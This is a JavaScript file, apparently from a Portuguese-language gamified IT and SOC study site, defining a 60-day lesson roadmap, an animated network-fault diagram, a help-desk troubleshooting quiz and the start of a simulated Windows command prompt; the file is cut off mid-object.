/* =========================================================================
   FÉRIAS TI — BASE REAL (v2.0 Cyber & Gamificada)
   Engine 100% JS Puro (sem frameworks externos)
   ========================================================================= */

const STORAGE_KEY = 'ferias_ti_progress_v1';

const LESSON_GROUPS = {
  redes: ['redes-1', 'redes-2', 'redes-3', 'redes-4'],
  sql: ['sql-1', 'sql-2', 'sql-3', 'sql-4', 'sql-5'],
  python: ['py-1', 'py-2', 'py-3', 'py-4', 'py-5', 'py-6', 'py-7', 'py-8', 'py-9'],
  parte2: ['p2-1', 'p2-2', 'p2-3', 'p2-4', 'p2-5'],
  parte3: ['p3-1', 'p3-2', 'p3-3', 'p3-4', 'p3-5']
};
const ALL_LESSONS = [...LESSON_GROUPS.redes, ...LESSON_GROUPS.sql, ...LESSON_GROUPS.python, ...LESSON_GROUPS.parte2, ...LESSON_GROUPS.parte3];

const LESSON_XP = {
  'redes-1': 30, 'redes-2': 30, 'redes-3': 30, 'redes-4': 40,
  'sql-1': 30, 'sql-2': 30, 'sql-3': 30, 'sql-4': 30, 'sql-5': 50,
  'py-1': 30, 'py-2': 30, 'py-3': 30, 'py-4': 30, 'py-5': 30,
  'py-6': 40, 'py-7': 60, 'py-8': 60, 'py-9': 60,
  'p2-1': 50, 'p2-2': 50, 'p2-3': 50, 'p2-4': 50, 'p2-5': 70,
  'p3-1': 50, 'p3-2': 80, 'p3-3': 100, 'p3-4': 50, 'p3-5': 60
};

const RANKS = [
  { level: 1, minXp: 0,    name: 'Recruta de TI' },
  { level: 2, minXp: 150,  name: 'Técnico Suporte N1' },
  { level: 3, minXp: 400,  name: 'Caçador de Logs' },
  { level: 4, minXp: 750,  name: 'Analista de Redes & Dados' },
  { level: 5, minXp: 1150, name: 'Operador SOC Jr / Dev Python' },
  { level: 6, minXp: 1700, name: 'Especialista Linux & Web' },
  { level: 7, minXp: 2350, name: 'Respondedor de Incidentes' },
  { level: 8, minXp: 3000, name: 'Pronto pro Mercado TI & Cyber 🏆' }
];

const ROADMAP_DAYS = [
  { day: 1,  tag: 'Redes',   tab: 'redes',    title: 'Mapa Vivo de Rede + Os 3 Personagens', desc: 'Brinque com o Diagrama Vivo (quebre DHCP, Gateway e DNS) e leia a Aula 1.1.' },
  { day: 2,  tag: 'Redes',   tab: 'redes',    title: 'DNS, DHCP + Mini-Jogo Plantão N1', desc: 'Leia Aula 1.2 e zere o Mini-Jogo "Plantão N1" até acertar 8/8 sem hesitar.' },
  { day: 3,  tag: 'Redes',   tab: 'redes',    title: 'Cabo vs Wi-Fi + Simulador CMD + Quiz N1', desc: 'Leia Aula 1.3, investigue os 3 cenários no terminal da Prática 1.4 e faça o Quiz.' },
  { day: 4,  tag: 'SQL',     tab: 'sql',      title: 'Tabelas (PK/FK), SELECT e WHERE básico', desc: 'Leia Aulas 2.1 e 2.2 e resolva os Desafios 1, 2 e 3 no Laboratório SQL.' },
  { day: 5,  tag: 'SQL',     tab: 'sql',      title: 'Filtros compostos: AND, OR, >= e LIKE', desc: 'Resolva os Desafios 4 e 5 no Laboratório SQL.' },
  { day: 6,  tag: 'SQL',     tab: 'sql',      title: 'ORDER BY, LIMIT e DISTINCT', desc: 'Leia Aula 2.3 e resolva o Desafio 6 no Laboratório SQL.' },
  { day: 7,  tag: 'SQL',     tab: 'sql',      title: 'INNER JOIN na mão (sem medo!)', desc: 'Leia Aula 2.4 e resolva os Desafios 7 e 8 no Laboratório SQL.' },
  { day: 8,  tag: 'SQL',     tab: 'sql',      title: 'INNER JOIN triplo + COUNT e GROUP BY', desc: 'Resolva os Desafios 9 e 10 no Laboratório SQL.' },
  { day: 9,  tag: 'SOC SQL', tab: 'sql',      title: '🕵️ Missões SOC no SQL (Desafios 11 e 12)', desc: 'Investigue a tabela logs_acesso e encontre qual IP fez ataque Brute Force!' },
  { day: 10, tag: 'Python',  tab: 'python',   title: 'Variáveis, Tipos, input() e f-strings', desc: 'Leia Aula 3.1, faça o teste de mesa e resolva 01_variaveis_e_input.py no VS Code.' },
  { day: 11, tag: 'Python',  tab: 'python',   title: 'Condicionais + Triagem de Rede N1', desc: 'Leia Aula 3.2 e resolva 02_condicionais.py no VS Code.' },
  { day: 12, tag: 'Python',  tab: 'python',   title: 'Laços Parte 1: for, range() e acumuladores', desc: 'Leia Aula 3.3 e resolva os exercícios 1 e 2 de 03_loops.py.' },
  { day: 13, tag: 'Python',  tab: 'python',   title: 'Laços Parte 2: while, break e bloqueio de login', desc: 'Complete o exercício 3 de 03_loops.py e faça o quiz da aula.' },
  { day: 14, tag: 'Python',  tab: 'python',   title: 'Listas Parte 1: índices, len() e append()', desc: 'Leia Aula 3.4 e resolva o exercício 1 de 04_listas.py.' },
  { day: 15, tag: 'Python',  tab: 'python',   title: 'Listas Parte 2: maior/média na mão e filtro de IPs', desc: 'Resolva os exercícios 2 e 3 de 04_listas.py sem usar max().' },
  { day: 16, tag: 'Python',  tab: 'python',   title: 'Dicionários e Contador de Frequência', desc: 'Leia Aula 3.5 e resolva 05_dicionarios.py no VS Code.' },
  { day: 17, tag: 'Python',  tab: 'python',   title: 'Funções Parte 1: def, parâmetros e return', desc: 'Leia Aula 3.6 e resolva o exercício 1 de 06_funcoes.py.' },
  { day: 18, tag: 'Python',  tab: 'python',   title: 'Funções Parte 2: funções com listas e dicts', desc: 'Resolva os exercícios 2 e 3 de 06_funcoes.py e faça o quiz.' },
  { day: 19, tag: 'Projeto', tab: 'python',   title: 'Mini HelpDesk N1 — Parte 1 (Menu, Abrir, Listar)', desc: 'Comece 07_projeto_helpdesk.py no VS Code.' },
  { day: 20, tag: 'Projeto', tab: 'python',   title: 'Mini HelpDesk N1 — Parte 2 (Buscar e Fechar)', desc: 'Implemente buscar_por_cliente e fechar_chamado.' },
  { day: 21, tag: 'Projeto', tab: 'python',   title: 'Mini HelpDesk N1 — Parte 3 (Estatísticas)', desc: 'Termine mostrar_estatisticas e faça commit no GitHub.' },
  { day: 22, tag: 'Cyber',   tab: 'python',   title: '🕵️ Script SOC: Analisador de Logs Brute Force', desc: 'Leia Aula 3.8 e resolva 08_analise_logs_soc.py lendo acessos.log!' },
  { day: 23, tag: 'Cyber',   tab: 'python',   title: '🔌 Script Redes: DNS + Checador Ético de Portas', desc: 'Leia Aula 3.9 e resolva 09_scanner_etico_socket.py testando 127.0.0.1!' },
  { day: 24, tag: 'Final P1', tab: 'simulado', title: '🎯 Fechamento Parte 1 + Simulado Geral', desc: 'Faça o Simulado de 12 questões, suba tudo pro GitHub e libere a Parte 2 (Janeiro)!' },
  // PARTE 2 — JANEIRO (DIAS 25 A 44)
  { day: 25, phase: 'p2', tag: 'Linux',    tab: 'parte2', title: 'Navegação Linux: /, /etc, /var/log e /tmp', desc: 'Leia Aula 2.1 e explore o Terminal Integrado usando pwd, ls -la e cd.' },
  { day: 26, phase: 'p2', tag: 'Linux',    tab: 'parte2', title: 'Permissões rwx e risco do chmod 777', desc: 'Pratique ls -la /opt/scripts e entenda 644 vs 755 vs 777.' },
  { day: 27, phase: 'p2', tag: 'Logs',     tab: 'parte2', title: 'grep e wc -l em /var/log/auth.log', desc: 'Leia Aula 2.2 e conte falhas de login usando pipe (|).' },
  { day: 28, phase: 'p2', tag: 'Logs',     tab: 'parte2', title: 'head, tail, sort e uniq -c em logs web', desc: 'Investigue /var/log/nginx/access.log procurando 404 e SQLi.' },
  { day: 29, phase: 'p2', tag: 'Web',      tab: 'parte2', title: 'HTTP, GET/POST e Status Codes (200–500)', desc: 'Leia Aula 2.3 e faça o quiz de status HTTP.' },
  { day: 30, phase: 'p2', tag: 'Web Sec',  tab: 'parte2', title: 'Headers HTTP com curl -I + OWASP (SQLi/XSS)', desc: 'Teste curl -I https://portal.empresa.local no terminal integrado.' },
  { day: 31, phase: 'p2', tag: 'Windows',  tab: 'parte2', title: 'Active Directory (OUs, reset senha e grupos)', desc: 'Leia Aula 2.4 e revise os chamados clássicos de AD no N1.' },
  { day: 32, phase: 'p2', tag: 'Windows',  tab: 'parte2', title: 'GPO, gpupdate /force, tasklist e sfc /scannow', desc: 'Faça o quiz da Aula 2.4 e anote a cola rápida.' },
  { day: 33, phase: 'p2', tag: 'Python 2', tab: 'parte2', title: 'Script 10: Monitor HTTP & Headers (urllib)', desc: 'Resolva python-pratica/10_http_e_status.py no VS Code.' },
  { day: 34, phase: 'p2', tag: 'Python 2', tab: 'parte2', title: 'Script 10: Revisão + Commit no GitHub', desc: 'Teste URLs válidas/inválidas e faça git push.' },
  { day: 35, phase: 'p2', tag: 'Python 2', tab: 'parte2', title: 'Script 11: Exportar CSV de chamados', desc: 'Exercício 1 de 11_relatorio_csv_chamados.py.' },
  { day: 36, phase: 'p2', tag: 'Python 2', tab: 'parte2', title: 'Script 11: Ler CSV e gerar resumo', desc: 'Exercício 2 de 11_relatorio_csv_chamados.py + git push.' },
  { day: 37, phase: 'p2', tag: 'Cyber',    tab: 'parte2', title: 'Script 12: Extrair IPs únicos com Regex (re)', desc: 'Exercício 1 de 12_regex_parser_logs.py lendo web_access.log.' },
  { day: 38, phase: 'p2', tag: 'Cyber',    tab: 'parte2', title: 'Script 12: Detectar SQLi e Web Scan', desc: 'Exercício 2 de 12_regex_parser_logs.py + git push.' },
  { day: 39, phase: 'p2', tag: 'Cyber',    tab: 'parte2', title: 'Script 13: Hash SHA-256 e efeito avalanche', desc: 'Exercícios 1 e 2 de 13_hash_e_senhas.py.' },
  { day: 40, phase: 'p2', tag: 'Cyber',    tab: 'parte2', title: 'Script 13: Avaliador de força de senha', desc: 'Exercício 3 de 13_hash_e_senhas.py + git push.' },
  { day: 41, phase: 'p2', tag: 'Revisão',  tab: 'parte2', title: 'Revisão prática no Terminal Linux (pipes)', desc: 'Rode 5 comandos seguidos combinando grep, sort e wc -l.' },
  { day: 42, phase: 'p2', tag: 'Lab',      tab: 'parte2', title: 'TryHackMe: Linux Fundamentals Part 1', desc: 'Faça uma sala prática no TryHackMe para reforçar o terminal.' },
  { day: 43, phase: 'p2', tag: 'Lab',      tab: 'parte2', title: 'TryHackMe: How Websites Work (HTTP)', desc: 'Conecte o que viu na Aula 2.3 com o lab guiado.' },
  { day: 44, phase: 'p2', tag: 'Marco 2',  tab: 'parte2', title: '📣 Fechamento Parte 2 + Push Geral Janeiro', desc: 'Suba todos os scripts 10–13 no GitHub e atualize seu LinkedIn!' },
  // PARTE 3 — FEVEREIRO (DIAS 45 A 60)
  { day: 45, phase: 'p3', tag: 'SOC',      tab: 'parte3', title: 'Ciclo de Resposta a Incidentes (5 fases)', desc: 'Leia Aula 3.1 e memorize: Detectar → Conter → Erradicar → Recuperar → Documentar.' },
  { day: 46, phase: 'p3', tag: 'Caso #1',  tab: 'parte3', title: '🚨 Caso Real #1: Brute Force SSH', desc: 'Investigue /var/log/auth.log no Terminal Integrado e resolva o caso.' },
  { day: 47, phase: 'p3', tag: 'Caso #2',  tab: 'parte3', title: '🚨 Caso Real #2: SQLi e Varredura Web', desc: 'Investigue /var/log/nginx/access.log e identifique os 2 atacantes.' },
  { day: 48, phase: 'p3', tag: 'Caso #3',  tab: 'parte3', title: '🚨 Caso Real #3: Script 777 & Processo Anômalo', desc: 'Use ps aux e ls -la /opt/scripts para achar o risco.' },
  { day: 49, phase: 'p3', tag: 'Caso #4',  tab: 'parte3', title: '🚨 Caso Real #4: Phishing no Financeiro', desc: 'Analise a evidência em /home/analista/evidencias/phishing.eml.' },
  { day: 50, phase: 'p3', tag: 'Caso #5',  tab: 'parte3', title: '🚨 Caso Real #5: Servidor Fora do Ar', desc: 'Use ss -tulnp, ip a e ping para diagnosticar a queda.' },
  { day: 51, phase: 'p3', tag: 'Revisão',  tab: 'parte3', title: 'Revisão dos 5 Casos Reais sem dica', desc: 'Explique em voz alta a causa raiz e a contenção de cada incidente.' },
  { day: 52, phase: 'p3', tag: 'Capstone', tab: 'parte3', title: 'Mini-SIEM: Planejar funções e testar entradas', desc: 'Abra python-pratica/14_mini_siem_triage.py no VS Code.' },
  { day: 53, phase: 'p3', tag: 'Capstone', tab: 'parte3', title: 'Mini-SIEM Parte 1: Hash SHA-256 de evidências', desc: 'Implemente calcular_sha256_arquivo() e teste.' },
  { day: 54, phase: 'p3', tag: 'Capstone', tab: 'parte3', title: 'Mini-SIEM Parte 2: Detector Brute Force', desc: 'Implemente analisar_brute_force(LOG_ACESSOS).' },
  { day: 55, phase: 'p3', tag: 'Capstone', tab: 'parte3', title: 'Mini-SIEM Parte 3: Detector SQLi / Web Scan', desc: 'Implemente analisar_ataques_web(LOG_WEB).' },
  { day: 56, phase: 'p3', tag: 'Capstone', tab: 'parte3', title: 'Mini-SIEM Parte 4: Exportar CSV + Git Push!', desc: 'Gere relatorio_incidentes.csv e suba pro GitHub!' },
  { day: 57, phase: 'p3', tag: 'Entrev.',  tab: 'parte3', title: 'Treino de Entrevista Técnica (STAR)', desc: 'Pratique em voz alta as 5 perguntas da Aula 3.4.' },
  { day: 58, phase: 'p3', tag: 'Carreira', tab: 'parte3', title: 'Revisão CV, GitHub Pinned e LinkedIn', desc: 'Atualize currículo com seus projetos reais (01 a 14).' },
  { day: 59, phase: 'p3', tag: 'Carreira', tab: 'parte3', title: 'Aplicar em vagas N1 / Estágio TI / SOC', desc: 'Envie 5–10 candidaturas focadas em SP (presencial/híbrido/remoto).' },
  { day: 60, phase: 'p3', tag: 'Formatura',tab: 'parte3', title: '🏆 Post Final de Fevereiro + Próximo Ciclo!', desc: 'Publique o Mini-SIEM no LinkedIn e marque o checklist completo!' }
];

/* =========================================================================
   DIAGRAMA VIVO DE REDE (SVG ANIMADO)
   ========================================================================= */
const NET_VISUAL_MODES = {
  ok: {
    fault: false,
    pcIp: '192.168.1.25', pcSub: 'IP válido na LAN', pcColor: '#34d399',
    dhcpColor: '#34d399', dhcpSub: 'Entregou IP + Gateway',
    gwColor: '#34d399', gwSub: 'Portão da rua OK',
    wanColor: '#34d399', wanSub: 'Link operadora OK',
    dnsColor: '#34d399', dnsSub: 'google.com → 142.250...',
    siteColor: '#34d399', siteSub: 'ABRE!',
    lines: { dhcp: '#34d399', gw: '#34d399', wan: '#34d399', dns: '#34d399', site: '#34d399' },
    pathX: [185, 735],
    faultPos: null,
    explain: '<strong>🟢 Tudo funcionando!</strong> O Recepcionista (DHCP) entregou um IP válido (<code>192.168.1.25</code>), o pacote passou pelo Portão (Gateway), saiu para a internet (<code>8.8.8.8</code>), consultou a Agenda (DNS) e abriu o site!',
    tests: 'ipconfig        -> 192.168.1.25 ✅\nping 192.168.1.1 -> Resposta 1ms ✅\nping 8.8.8.8     -> Resposta 14ms ✅\nping google.com  -> Resposta 16ms ✅'
  },
  dhcp: {
    fault: true,
    pcIp: '169.254.88.19', pcSub: '⚠️ APIPA (sem DHCP!)', pcColor: '#fb7185',
    dhcpColor: '#fb7185', dhcpSub: '❌ NÃO RESPONDEU!',
    gwColor: '#475569', gwSub: 'Sem rota definida',
    wanColor: '#475569', wanSub: 'Inalcançável',
    dnsColor: '#475569', dnsSub: 'Inalcançável',
    siteColor: '#475569', siteSub: 'OFFLINE',
    lines: { dhcp: '#fb7185', gw: '#475569', wan: '#475569', dns: '#475569', site: '#475569' },
    pathX: [185, 225],
    faultPos: { x: 115, y: 138, text: '❌ DHCP FALHOU (169.254)' },
    explain: '<strong>🔴 Falha no DHCP (Recepcionista sumiu!):</strong> O PC pediu um IP automático e ninguém respondeu. O Windows inventou o IP provisório <code>169.254.88.19</code> (APIPA) e ficou <strong>sem Gateway</strong>. O pacote nem sai da máquina!',
    tests: 'ipconfig        -> 169.254.88.19 ❌\nGateway Padrão  -> (em branco) ❌\nping 192.168.1.1 -> Falha geral ❌\nping 8.8.8.8     -> Falha geral ❌'
  },
  gw: {
    fault: true,
    pcIp: '192.168.1.25', pcSub: 'IP válido na LAN', pcColor: '#34d399',
    dhcpColor: '#34d399', dhcpSub: 'IP OK (estático/antigo)',
    gwColor: '#fb7185', gwSub: '❌ ROTEADOR FORA!',
    wanColor: '#475569', wanSub: 'Bloqueado no portão',
    dnsColor: '#475569', dnsSub: 'Inalcançável',
    siteColor: '#475569', siteSub: 'OFFLINE',
    lines: { dhcp: '#34d399', gw: '#fb7185', wan: '#475569', dns: '#475569', site: '#475569' },
    pathX: [185, 285],
    faultPos: { x: 362, y: 114, text: '❌ TRAVOU NO GATEWAY' },
    explain: '<strong>🔴 Falha no Gateway (Portão da Rua trancado!):</strong> Seu PC até tem IP <code>192.168.1.25</code>, mas o roteador <code>192.168.1.1</code> não responde (cabo solto, switch desligado ou roteador travado). Nada sai para fora.',
    tests: 'ipconfig        -> 192.168.1.25 ✅\nping 192.168.1.1 -> Esgotado tempo ❌\nping 8.8.8.8     -> Esgotado tempo ❌\nping google.com  -> Falhou ❌'
  },
  wan: {
    fault: true,
    pcIp: '192.168.1.25', pcSub: 'IP válido na LAN', pcColor: '#34d399',
    dhcpColor: '#34d399', dhcpSub: 'Entregou IP + Gateway',
    gwColor: '#34d399', gwSub: 'Portão da rua OK',
    wanColor: '#fb7185', wanSub: '❌ FIBRA / OPERADORA CAIU!',
    dnsColor: '#475569', dnsSub: 'Inalcançável',
    siteColor: '#475569', siteSub: 'OFFLINE',
    lines: { dhcp: '#34d399', gw: '#34d399', wan: '#fb7185', dns: '#475569', site: '#475569' },
    pathX: [185, 535],
    faultPos: { x: 612, y: 114, text: '❌ LINK OPERADORA CAIU' },
    explain: '<strong>🔴 Falha na Operadora (WAN caiu!):</strong> Sua rede interna está perfeita (o Gateway <code>192.168.1.1</code> responde ✅), mas depois do roteador o sinal da operadora caiu — nem o IP <code>8.8.8.8</code> responde ❌.',
    tests: 'ipconfig        -> 192.168.1.25 ✅\nping 192.168.1.1 -> Resposta 1ms ✅\nping 8.8.8.8     -> Esgotado tempo ❌\nping google.com  -> Falhou ❌'
  },
  dns: {
    fault: true,
    pcIp: '192.168.1.25', pcSub: 'IP válido na LAN', pcColor: '#34d399',
    dhcpColor: '#34d399', dhcpSub: 'Entregou IP + Gateway',
    gwColor: '#34d399', gwSub: 'Portão da rua OK',
    wanColor: '#34d399', wanSub: 'Internet por IP OK!',
    dnsColor: '#fb7185', dnsSub: '❌ AGENDA QUEBROU!',
    siteColor: '#fb7185', siteSub: 'NÃO ABRE',
    lines: { dhcp: '#34d399', gw: '#34d399', wan: '#34d399', dns: '#fb7185', site: '#fb7185' },
    pathX: [185, 612],
    faultPos: { x: 612, y: 138, text: '❌ DNS FALHOU (SEM NOME)' },
    explain: '<strong>🔴 Falha de DNS (Agenda de Contatos quebrou!):</strong> Olha o detalhe mais cobrado em entrevista: o Gateway responde ✅ e <code>ping 8.8.8.8</code> funciona ✅ (internet por número está viva!), mas procurar pelo <strong>nome</strong> <code>google.com</code> falha ❌!',
    tests: 'ipconfig        -> 192.168.1.25 ✅\nping 192.168.1.1 -> Resposta 1ms ✅\nping 8.8.8.8     -> Resposta 14ms ✅\nping google.com  -> Host não encontrado ❌'
  }
};

let currentNetVisual = 'ok';
let packetAnimFrame = null;
let packetT = 0;

function setNetVisual(mode) {
  currentNetVisual = mode;
  const cfg = NET_VISUAL_MODES[mode];
  document.querySelectorAll('.net-mode-btn').forEach(b => b.classList.remove('active', 'fault'));
  const btn = document.getElementById('netmode-' + mode);
  if (btn) {
    btn.classList.add('active');
    if (cfg.fault) btn.classList.add('fault');
  }

  const setStroke = (id, col) => { const el = document.getElementById(id); if (el) el.setAttribute('stroke', col); };
  const setText = (id, txt, col) => {
    const el = document.getElementById(id);
    if (!el) return;
    el.textContent = txt;
    if (col) el.setAttribute('fill', col);
  };

  setStroke('node-pc', cfg.pcColor);
  setStroke('node-dhcp', cfg.dhcpColor);
  setStroke('node-gw', cfg.gwColor);
  setStroke('node-wan', cfg.wanColor);
  setStroke('node-dns', cfg.dnsColor);
  setStroke('node-site', cfg.siteColor);

  setStroke('line-pc-dhcp', cfg.lines.dhcp);
  setStroke('line-pc-gw', cfg.lines.gw);
  setStroke('line-gw-wan', cfg.lines.wan);
  setStroke('line-wan-dns', cfg.lines.dns);
  setStroke('line-wan-site', cfg.lines.site);

  setText('svg-pc-ip', cfg.pcIp, cfg.pcColor);
  setText('svg-pc-sub', cfg.pcSub, cfg.fault && mode === 'dhcp' ? '#fb7185' : '#9aa9cf');
  setText('svg-dhcp-sub', cfg.dhcpSub, cfg.dhcpColor);
  setText('svg-gw-sub', cfg.gwSub, cfg.gwColor === '#fb7185' ? '#fb7185' : '#9aa9cf');
  setText('svg-wan-sub', cfg.wanSub, cfg.wanColor === '#fb7185' ? '#fb7185' : '#9aa9cf');
  setText('svg-dns-sub', cfg.dnsSub, cfg.dnsColor);
  setText('svg-site-sub', cfg.siteSub, cfg.siteColor);

  const marker = document.getElementById('faultMarker');
  if (cfg.faultPos) {
    marker.setAttribute('x', cfg.faultPos.x);
    marker.setAttribute('y', cfg.faultPos.y);
    marker.textContent = cfg.faultPos.text;
    marker.setAttribute('opacity', '1');
  } else {
    marker.setAttribute('opacity', '0');
  }

  const dot = document.getElementById('packetDot');
  dot.setAttribute('fill', cfg.fault ? '#fb7185' : '#22d3ee');

  document.getElementById('netExplainBox').innerHTML = cfg.explain;
  document.getElementById('netTestsBox').textContent = cfg.tests;
  packetT = 0;
}

function animatePacketLoop() {
  const cfg = NET_VISUAL_MODES[currentNetVisual];
  const dot = document.getElementById('packetDot');
  if (dot && cfg) {
    packetT += 0.014;
    if (packetT > 1) packetT = 0;
    const x = cfg.pathX[0] + (cfg.pathX[1] - cfg.pathX[0]) * packetT;
    dot.setAttribute('cx', x.toFixed(1));
  }
  packetAnimFrame = requestAnimationFrame(animatePacketLoop);
}

/* =========================================================================
   MINI-JOGO ARCADE: PLANTÃO N1 — QUAL SERVIÇO QUEBROU?
   ========================================================================= */
const ARCADE_ROUNDS = [
  { id: '#201', msg: 'Usuária do RH: "O Chrome não abre nenhum site, mas o sistema interno funciona!"', clue: 'Testes: ping 192.168.1.1 ✅ | ping 8.8.8.8 ✅ (15ms) | ping google.com ❌ (host não encontrado)', ans: 'DNS', exp: 'Se 8.8.8.8 respondeu, a internet e o Gateway estão vivos! Só falhou traduzir o nome -> DNS.' },
  { id: '#202', msg: 'Computador da Recepção ficou com ícone de globo "Sem acesso à internet" após reiniciar.', clue: 'ipconfig: IPv4 = 169.254.41.18 | Máscara = 255.255.0.0 | Gateway Padrão = (vazio)', ans: 'DHCP', exp: 'Viu 169.254.x.x (APIPA) sem Gateway? O Recepcionista (DHCP) não entregou IP!' },
  { id: '#203', msg: 'Escritório inteiro sem internet, mas o Wi-Fi conecta normalmente e todos pegam IP 192.168.1.x.', clue: 'Testes: ping 192.168.1.1 ✅ (1ms) | ping 8.8.8.8 ❌ (Esgotado tempo limite)', ans: 'WAN', exp: 'O Gateway (192.168.1.1) respondeu, então a rede interna está boa. Quem caiu foi o link da operadora (WAN)!' },
  { id: '#204', msg: 'Estação do Financeiro tem IP manual 192.168.1.50, mas não acessa nem o roteador nem a internet.', clue: 'Testes: ping 192.168.1.1 ❌ (Esgotado tempo limite) | LED do cabo RJ-45 apagado.', ans: 'GATEWAY', exp: 'Não chega nem no Gateway (192.168.1.1) -> problema no portão/rede local (cabo, porta do switch ou roteador).' },
  { id: '#205', msg: 'Cliente reclama: "Se eu digitar 142.250.219.14 abre, mas digitando google.com não vai!"', clue: 'nslookup google.com -> DNS request timed out', ans: 'DNS', exp: 'Clássico de DNS! Por número (IP) funciona, mas a Agenda de Nomes (DNS) não responde.' },
  { id: '#206', msg: 'Notebook novo espetado no cabo de rede pegou IP 169.254.200.5 e não navega.', clue: 'ipconfig /all -> DHCP Habilitado: Sim | Servidor DHCP: (não localizado)', ans: 'DHCP', exp: '169.254.x.x = APIPA. O computador não recebeu resposta do servidor DHCP.' },
  { id: '#207', msg: 'Gerente liga: "Meu PC responde ping 127.0.0.1, tem IP 192.168.1.33, mas falha até ao pingar 192.168.1.1."', clue: 'Testes: ping 127.0.0.1 ✅ | ping 192.168.1.1 ❌', ans: 'GATEWAY', exp: 'A placa do PC está OK (127.0.0.1 ✅), mas não consegue chegar no Gateway (192.168.1.1) -> rede local/cabo/roteador.' },
  { id: '#208', msg: 'Modem da fibra está com luz vermelha LOS piscando. Rede interna ok, mas nada externo pinga.', clue: 'Testes: ping 192.168.1.1 ✅ | ping 8.8.8.8 ❌ | ping 1.1.1.1 ❌', ans: 'WAN', exp: 'Chega no Gateway, mas não alcança nenhum IP externo (8.8.8.8 / 1.1.1.1) -> link externo da operadora (WAN) caiu!' }
];

const ARCADE_CHOICES = [
  { key: 'DHCP',    label: '🎟️ DHCP', sub: 'Recepcionista (IP 169.254.x.x)' },
  { key: 'GATEWAY', label: '🚪 GATEWAY / REDE LOCAL', sub: 'Portão da rua / Cabo / Wi-Fi' },
  { key: 'WAN',     label: '🌍 OPERADORA (WAN)', sub: 'Chega no Gateway, não chega no 8.8.8.8' },
  { key: 'DNS',     label: '📖 DNS', sub: 'Agenda (8.8.8.8 ✅, google.com ❌)' }
];

let arcadeIdx = 0;
let arcadeScore = 0;
let arcadeCombo = 0;

function startArcadeGame() {
  arcadeIdx = 0;
  arcadeScore = 0;
  arcadeCombo = 0;
  renderArcadeRound();
}

function renderArcadeRound() {
  const fb = document.getElementById('arcadeFeedback');
  fb.className = 'arcade-feedback';
  fb.innerHTML = '';
  document.getElementById('arcadeNextBtn').style.display = 'none';

  if (arcadeIdx >= ARCADE_ROUNDS.length) {
    document.getElementById('arcadeProgress').textContent = `Fim! ${arcadeScore}/${ARCADE_ROUNDS.length} acertos`;
    document.getElementById('arcadeTicketId').textContent = 'PLANTÃO ENCERRADO 🎉';
    document.getElementById('arcadeTicketMsg').textContent = arcadeScore >= 7
      ? `Brabo demais! Você acertou ${arcadeScore} de ${ARCADE_ROUNDS.length} chamados — já tá pronto pra responder Redes em entrevista N1!`
      : `Você acertou ${arcadeScore} de ${ARCADE_ROUNDS.length}. Dá uma olhada no Diagrama Vivo acima e joga mais uma rodada pra cravar 8/8!`;
    document.getElementById('arcadeTicketClue').textContent = 'Clique em "🔄 Reiniciar" quando quiser treinar de novo.';
    document.getElementById('arcadeOptions').innerHTML = '';
    if (arcadeScore >= 6 && !state.arcadeMastered) {
      state.arcadeMastered = true;
      saveState();
      syncProgressUI(true, '+80 XP — Plantão N1 dominado! 🎖️');
      fireConfetti();
    }
    return;
  }

  const r = ARCADE_ROUNDS[arcadeIdx];
  document.getElementById('arcadeProgress').textContent = `Chamado ${arcadeIdx + 1}/${ARCADE_ROUNDS.length}`;
  document.getElementById('arcadeCombo').textContent = `🔥 Combo: ${arcadeCombo}`;
  document.getElementById('arcadeTicketId').textContent = `CHAMADO ${r.id} • PLANTÃO SUPORTE N1`;
  document.getElementById('arcadeTicketMsg').textContent = r.msg;
  document.getElementById('arcadeTicketClue').textContent = r.clue;

  document.getElementById('arcadeOptions').innerHTML = ARCADE_CHOICES.map(ch => `
    <button class="arcade-opt" data-key="${ch.key}" onclick="answerArcade('${ch.key}', this)">
      ${ch.label}
      <span>${ch.sub}</span>
    </button>
  `).join('');
}

function answerArcade(choiceKey, btn) {
  const r = ARCADE_ROUNDS[arcadeIdx];
  const buttons = document.querySelectorAll('#arcadeOptions .arcade-opt');
  buttons.forEach(b => {
    b.disabled = true;
    if (b.dataset.key === r.ans) b.classList.add('correct');
    else if (b.dataset.key === choiceKey) b.classList.add('wrong');
  });

  const fb = document.getElementById('arcadeFeedback');
  if (choiceKey === r.ans) {
    arcadeScore++;
    arcadeCombo++;
    fb.className = 'arcade-feedback show ok';
    fb.innerHTML = `✅ <strong>Na mosca!</strong> ${r.exp}`;
  } else {
    arcadeCombo = 0;
    fb.className = 'arcade-feedback show err';
    fb.innerHTML = `❌ <strong>Quase! Era ${r.ans}.</strong> ${r.exp}`;
  }
  document.getElementById('arcadeCombo').textContent = `🔥 Combo: ${arcadeCombo}`;
  const nextBtn = document.getElementById('arcadeNextBtn');
  nextBtn.style.display = 'inline-flex';
  nextBtn.textContent = arcadeIdx === ARCADE_ROUNDS.length - 1 ? 'Ver Resultado Final 🏆' : 'Próximo Chamado →';
}

function nextArcadeRound() {
  arcadeIdx++;
  renderArcadeRound();
}

/* =========================================================================
   SIMULADOR CMD + QUIZZES
   ========================================================================= */
const NET_SCENARIOS = {
  ok: {
    banner: 'Cenário A carregado: Estação EST-014 (Rede funcionando normalmente).\nDigite "help" para ver os comandos ou teste ipconfig e ping.',
    ipconfig: 'Configuração de IP do Windows\n\nAdaptador Ethernet Ethernet0:\n   Sufixo DNS específico de conexão. . . : empresa.local\n   Endereço IPv4 . . . . . . . . . . . . : 192.168.1.25\n   Máscara de Sub-rede . . . . . . . . . : 255.255.255.0\n   Gateway Padrão. . . . . . . . . . . . : 192.168.1.1',
    ipconfigAll: 'Configuração de IP do Windows\n   Nome do host. . . . . . . : EST-014\n   DHCP Habilitado . . . . . : Sim\n   Endereço IPv4 . . . . . . : 192.168.1.25\n   Máscara de Sub-rede . . . : 255.255.255.0\n   Gateway Padrão. . . . . . : 192.168.1.1\n   Servidor DHCP . . . . . . : 192.168.1.1\n   Servidores DNS. . . . . . : 8.8.8.8 / 1.1.1.1',
    pingGateway: true, pingInternetIp: true, pingDomain: true, nslookupOk: true
  },
  dns: {
    banner: 'Cenário B (Chamado #401): Usuário do Financeiro reclama que "nenhum site abre".\nUse ipconfig, ping 192.168.1.1, ping 8.8.8.8 e ping google.com para investigar!',
    ipconfig: 'Configuração de IP do Windows\n\nAdaptador Ethernet Ethernet0:\n   Sufixo DNS específico de conexão. . . : empresa.local\n   Endereço IPv4 . . . . . . . . . . . . : 192.168.1.42\n   Máscara de Sub-rede . . . . . . . . . : 255.255.255.0\n   Gateway Padrão. . . . . . . . . . . . : 192.168.1.1',
